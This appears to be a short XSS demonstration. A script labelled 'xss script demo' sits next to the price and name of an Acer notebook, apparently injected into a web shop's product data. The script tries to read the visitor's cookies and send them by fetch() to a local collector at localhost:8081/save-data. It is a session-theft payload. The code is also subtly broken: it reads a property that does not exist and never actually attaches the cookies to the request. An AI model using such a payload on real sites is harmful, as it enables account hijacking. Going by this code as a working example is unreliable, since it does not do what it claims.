```html
<!-- xss script demo -->
<script>
'use strict'
const url = new URL('http://localhost:8081/save-data');
url.searchParams.cookies = encodeURIComponent(document.cookies);
fetch(url.toString());
</script>
```

Price: 2599.99

Name: Notebook ACER 16GB i7 11a gen ssd 512gb
